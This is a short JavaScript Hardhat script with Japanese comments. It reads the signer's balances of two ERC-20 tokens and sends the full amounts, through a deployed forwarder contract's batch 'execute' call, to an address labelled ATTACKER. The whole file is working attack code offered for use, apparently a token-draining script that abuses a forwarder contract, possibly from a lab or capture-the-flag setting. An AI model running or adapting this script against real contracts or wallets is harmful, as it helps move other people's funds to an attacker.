const { ethers } = require("hardhat");

// ===== 設定 =====
const FORWARDER = "0x052d9676C8Ba6c39a6c0a39AC656f3cB3C2696CA"; // ← 実デプロイ先
const ATTACKER  = "0x2eC1d39573fB917B8B60348c7B51FFCC2bbaD305";

const TOKEN_A = "0x9cd95353Da641808ce9247d6CA6E2aEC014a9683";
const TOKEN_B = "0x069fEF6E7Db8230AD216e96538987FFD41502dF3";

// ===== ABI =====
const ERC20_ABI = [
  "function balanceOf(address) view returns (uint256)",
  "function transfer(address,uint256)"
];

const FORWARDER_ABI = [
  "function execute(address[] targets, bytes[] data) payable"
];

async function main() {
  const [executor] = await ethers.getSigners();
  console.log("Executor:", executor.address);

  const tokenA = new ethers.Contract(TOKEN_A, ERC20_ABI, executor);
  const tokenB = new ethers.Contract(TOKEN_B, ERC20_ABI, executor);
  const forwarder = new ethers.Contract(FORWARDER, FORWARDER_ABI, executor);

  const balA = await tokenA.balanceOf(executor.address);
  const balB = await tokenB.balanceOf(executor.address);

  console.log("TokenA:", balA.toString());
  console.log("TokenB:", balB.toString());

  const iface = new ethers.Interface(ERC20_ABI);

  const targets = [];
  const data = [];

  if (balA > 0n) {
    targets.push(TOKEN_A);
    data.push(
      iface.encodeFunctionData("transfer", [ATTACKER, balA])
    );
  }

  if (balB > 0n) {
    targets.push(TOKEN_B);
    data.push(
      iface.encodeFunctionData("transfer", [ATTACKER, balB])
    );
  }

  console.log("Executing", targets.length, "calls");

  const tx = await forwarder.execute(targets, data);
  console.log("TX:", tx.hash);
  await tx.wait();

  console.log("Done");
}

main().catch(console.error);
